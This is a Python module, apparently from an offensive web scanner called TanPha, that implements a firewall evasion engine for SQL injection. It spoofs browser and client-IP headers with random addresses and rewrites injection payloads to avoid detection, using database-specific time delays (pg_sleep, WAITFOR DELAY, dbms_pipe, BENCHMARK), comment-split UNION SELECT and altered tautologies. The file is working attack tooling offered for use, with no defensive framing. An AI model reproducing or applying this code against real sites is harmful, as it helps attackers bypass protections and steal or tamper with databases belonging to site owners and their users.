"""WAF Evasion Engine V5.1 for TanPha V5. DB-Aware with Multi-Technique Bypass."""
import random
import re
from network.config import EvasionLevel

class EvasionEngine:
    def __init__(self, level: EvasionLevel, db_type: str = "mysql"):
        self.level = level
        self.db_type = db_type.lower()
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2.1 Safari/605.1.15"
        ]
        self.sleep_pattern = re.compile(r"(?i)SLEEP\s*\(\s*(\d+)\s*\)")

    def get_spoofed_headers(self) -> dict:
        headers = {}
        if self.level in (EvasionLevel.STANDARD, EvasionLevel.AGGRESSIVE):
            headers["User-Agent"] = random.choice(self.user_agents)
            headers["Accept-Language"] = "en-US,en;q=0.9"
            if self.level == EvasionLevel.AGGRESSIVE:
                headers["X-Forwarded-For"] = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
                headers["X-Real-IP"] = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        return headers

    def obfuscate_payload(self, payload: str, attack_type: str = "sqli") -> str:
        if self.level == EvasionLevel.NONE:
            return payload
        if attack_type == "sqli":
            return self._semantic_sqli_evasion(payload)
        return payload

    def _semantic_sqli_evasion(self, payload: str) -> str:
        mutated = payload

        if self.level in (EvasionLevel.STANDARD, EvasionLevel.AGGRESSIVE):
            # 1. Time-Based Evasion
            if self.sleep_pattern.search(mutated):
                if self.db_type == "postgres":
                    mutated = self.sleep_pattern.sub(r"pg_sleep(\1)", mutated)
                elif self.db_type == "mssql":
                    mutated = self.sleep_pattern.sub(r"WAITFOR DELAY '0:0:\1'", mutated)
                elif self.db_type == "oracle":
                    mutated = self.sleep_pattern.sub(r"dbms_pipe.receive_message(('a'),\1)", mutated)
                else:
                    mutated = self.sleep_pattern.sub(r"BENCHMARK(\1 * 10000000, MD5(1))", mutated)

            # 2. UNION Keyword Splitting (BY-PASS WAF)
            if "UNION" in mutated.upper() and "SELECT" in mutated.upper():
                r = random.random()
                if r < 0.5:
                    mutated = re.sub(r"(?i)UNION\s+SELECT", "UNION/**/SELECT", mutated)
                    mutated = re.sub(r"(?i)UNION\s+ALL\s+SELECT", "UNION/**/ALL/**/SELECT", mutated)
                else:
                    mutated = re.sub(r"(?i)UNION\s+SELECT", "UNION ALL SELECT", mutated)

            # 3. Logic Bypass
            if self.level == EvasionLevel.AGGRESSIVE:
                mutated = mutated.replace("1=1", "2>1")
                mutated = mutated.replace("1=2", "2<1")
                
        return mutated
